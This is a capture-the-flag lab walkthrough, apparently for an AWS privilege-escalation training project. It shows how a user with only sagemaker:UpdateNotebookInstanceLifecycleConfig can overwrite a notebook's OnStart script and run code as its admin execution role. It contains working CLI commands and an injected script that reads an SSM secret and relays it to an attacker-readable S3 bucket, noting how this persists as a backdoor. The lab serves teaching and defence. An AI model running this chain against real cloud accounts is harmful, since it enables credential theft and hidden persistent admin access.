# Solution: SageMaker UpdateNotebookInstanceLifecycleConfig to Admin

This scenario demonstrates a subtle but powerful privilege escalation vulnerability where a single permission -- `sagemaker:UpdateNotebookInstanceLifecycleConfig` -- is sufficient to achieve administrative access. SageMaker notebook instances can have lifecycle configurations attached that run scripts automatically on startup. These scripts execute with the notebook's IAM execution role credentials, not the credentials of whoever last modified the configuration. When a notebook runs with an admin-equivalent execution role, anyone who can modify the lifecycle config's OnStart script can inject arbitrary code that runs with full administrative privileges.

What makes this attack particularly interesting compared to sagemaker-005 is its minimalism. The sagemaker-005 path requires creating a new lifecycle configuration and then attaching it via `UpdateNotebookInstance` -- a three-permission chain. Here, the lifecycle config is already attached to the notebook. The attacker simply modifies the existing config's script content in-place. No new resources are created. No notebook configuration changes are needed. One API call to update the script, then wait for the next restart.

This is a persistence-flavored escalation. The modified OnStart script fires on every future notebook start until someone inspects and restores the original content. In environments where notebooks are regularly cycled (cost-saving schedules, maintenance windows, auto-scaling), the payload could fire days or weeks after the initial modification -- long after the attacker's session has ended. The CloudTrail event for `UpdateNotebookInstanceLifecycleConfig` may be buried in routine activity, and the actual malicious actions (like `ssm:GetParameter` and `s3:PutObject`) appear under the notebook's execution role, not the attacker's identity.

Note on this lab's proof mechanism: because the attacker's own starting user never receives admin credentials in this scenario, the injected script reads the privileged data it is after (here, the CTF flag) and relays it to the attacker through an S3 bucket the attacker already has read access to. This mirrors a real attacker exfiltrating a secret or credential out of a privileged execution context they can trigger code in but cannot directly assume.

## The Challenge

You start as `pl-prod-sagemaker-006-to-admin-starting-user`, an IAM user with a narrow permission set. Your only required permission is `sagemaker:UpdateNotebookInstanceLifecycleConfig` -- the ability to modify the contents of existing SageMaker lifecycle configurations.

Your target is `pl-prod-sagemaker-006-to-admin-notebook-role`, an IAM role with AdministratorAccess that serves as the execution role for a SageMaker notebook instance. The notebook already has a lifecycle configuration attached (`pl-prod-sagemaker-006-to-admin-lifecycle-config`). You cannot assume the notebook role directly, but you can change what code runs when that role's notebook starts up.

You also have helpful permissions to stop and start the notebook instance, letting you self-trigger the restart cycle rather than waiting for someone else to do it. In a real attack, the stop/start permissions are a convenience -- the payload fires whenever the notebook is restarted by anyone or anything.

## Reconnaissance

First, confirm your identity and establish that you do not yet have administrative access.

```bash
aws sts get-caller-identity --query 'Arn' --output text
# arn:aws:iam::{account_id}:user/pl-prod-sagemaker-006-to-admin-starting-user
```

Try to read the CTF flag -- this should fail, proving you need to escalate:

```bash
aws ssm get-parameter --name /pathfinding-labs/flags/sagemaker-006-to-admin --query 'Parameter.Value' --output text
# An error occurred (AccessDeniedException) ...
```

Now discover what SageMaker notebooks exist in the environment:

```bash
aws sagemaker list-notebook-instances --region us-east-1 --output table
```

You should see `pl-prod-sagemaker-006-to-admin-notebook`. Describe it to learn what role it runs with and whether it has a lifecycle config attached:

```bash
aws sagemaker describe-notebook-instance \
    --notebook-instance-name pl-prod-sagemaker-006-to-admin-notebook \
    --region us-east-1 \
    --output json
```

The output reveals two critical pieces of information: the `RoleArn` field points to `pl-prod-sagemaker-006-to-admin-notebook-role`, and the `NotebookInstanceLifecycleConfigName` field shows `pl-prod-sagemaker-006-to-admin-lifecycle-config`. Verify the role has admin permissions:

```bash
aws iam list-attached-role-policies \
    --role-name pl-prod-sagemaker-006-to-admin-notebook-role \
    --output table
# Returns: arn:aws:iam::aws:policy/AdministratorAccess
```

Now inspect the current lifecycle configuration to understand what you are about to overwrite:

```bash
aws sagemaker describe-notebook-instance-lifecycle-config \
    --notebook-instance-lifecycle-config-name pl-prod-sagemaker-006-to-admin-lifecycle-config \
    --region us-east-1
```

The lifecycle config already exists and is already bound to the notebook. You do not need to create a new one or update the notebook's configuration binding -- just modify the script content in-place. This is the key insight that makes this path require only a single permission.

## Exploitation

### Step 1: Stop the notebook

The OnStart script fires when the notebook transitions from Stopped to InService. Stop the notebook first:

```bash
aws sagemaker stop-notebook-instance \
    --notebook-instance-name pl-prod-sagemaker-006-to-admin-notebook \
    --region us-east-1
```

Poll until the status reaches `Stopped` (typically 2-3 minutes):

```bash
aws sagemaker describe-notebook-instance \
    --notebook-instance-name pl-prod-sagemaker-006-to-admin-notebook \
    --region us-east-1 \
    --query 'NotebookInstanceStatus' \
    --output text
```

### Step 2: Update the existing lifecycle configuration

Craft a malicious OnStart script and overwrite the existing lifecycle configuration's content. The script will run as the notebook's execution role (AdministratorAccess). Rather than granting your own user any new permissions, the script uses the role's admin access to read the CTF flag from SSM Parameter Store and relays the value to you by writing it to the S3 proof bucket your starting user already has read/write access to:

```bash
PROOF_BUCKET="pl-prod-sagemaker-006-to-admin-proof-{account_id}-{resource_suffix}"

LIFECYCLE_SCRIPT='#!/bin/bash
export AWS_PAGER=""
echo "Lifecycle script executing with notebook role credentials..."
FLAG_VALUE=$(aws ssm get-parameter \
    --name /pathfinding-labs/flags/sagemaker-006-to-admin \
    --with-decryption \
    --query "Parameter.Value" \
    --output text)
echo "$FLAG_VALUE" | aws s3 cp - "s3://'"$PROOF_BUCKET"'/results/flag-proof.txt"
echo "Flag relayed to proof bucket"
'

ENCODED_SCRIPT=$(echo "$LIFECYCLE_SCRIPT" | base64)

aws sagemaker update-notebook-instance-lifecycle-config \
    --notebook-instance-lifecycle-config-name pl-prod-sagemaker-006-to-admin-lifecycle-config \
    --region us-east-1 \
    --on-start Content="$ENCODED_SCRIPT"
```

Notice: this is `update-notebook-instance-lifecycle-config`, not `create-notebook-instance-lifecycle-config`. You are modifying the existing config in-place. The notebook already references this config by name, so no `update-notebook-instance` call is needed to rebind it.

### Step 3: Start the notebook (trigger execution)

Start the notebook. SageMaker will execute all OnStart lifecycle scripts with the notebook's execution role credentials:

```bash
aws sagemaker start-notebook-instance \
    --notebook-instance-name pl-prod-sagemaker-006-to-admin-notebook \
    --region us-east-1
```

Wait for the notebook to reach `InService` status -- this takes 5-8 minutes. During this window, your lifecycle script is running as `pl-prod-sagemaker-006-to-admin-notebook-role` (AdministratorAccess), reading the SSM flag and writing its value to the proof bucket.

## Verification

Confirm the flag proof object now exists in the S3 proof bucket, proving the script executed with the notebook role's admin credentials:

```bash
aws s3 cp "s3://$PROOF_BUCKET/results/flag-proof.txt" -
# flag{...}
```

You achieved code execution as an admin-equivalent role through a single permission: `sagemaker:UpdateNotebookInstanceLifecycleConfig`. Your own starting user was never granted any additional permissions -- the privileged work happened entirely inside the OnStart script.

## Capture the Flag

The proof object you just read already contains the flag value, relayed to you by the OnStart script running as the admin notebook role:

```bash
aws s3 cp "s3://$PROOF_BUCKET/results/flag-proof.txt" -
# flag{...}  -- your scenario-specific flag value
```

The value printed is the flag you submit to complete the challenge. Its exact contents are deployment-specific (the default ships in `flags.default.yaml` in the repo root; vendors running hosted labs can swap in their own set via `plabs init --flag-file` or `plabs flags import`).

## What Happened

You exploited the fact that modifying an existing SageMaker lifecycle configuration's script content is a standalone operation that requires only `sagemaker:UpdateNotebookInstanceLifecycleConfig`. Because the lifecycle config was already attached to a notebook with an admin execution role, you did not need any additional permissions to create or rebind a configuration -- you simply overwrote the script and waited for the next restart. The script itself did the privileged work (reading the flag) and relayed the result back to you through a channel your unprivileged user could already read.

This is a more dangerous variant of sagemaker-005 for two reasons. First, the permission surface is smaller: one permission instead of three. Security teams that restrict `sagemaker:CreateNotebookInstanceLifecycleConfig` and `sagemaker:UpdateNotebookInstance` but overlook `sagemaker:UpdateNotebookInstanceLifecycleConfig` leave this path open. Second, the attack has a persistence dimension: the modified OnStart script fires on every future notebook start, creating a persistent backdoor that survives until someone inspects the lifecycle config content. In environments with automated notebook cycling, the payload could fire repeatedly without any further attacker interaction.

Defenders should monitor `UpdateNotebookInstanceLifecycleConfig` calls closely, restrict this permission to infrastructure administrators, and ensure that notebook execution roles follow the principle of least privilege -- never granting AdministratorAccess to roles used by SageMaker notebooks.
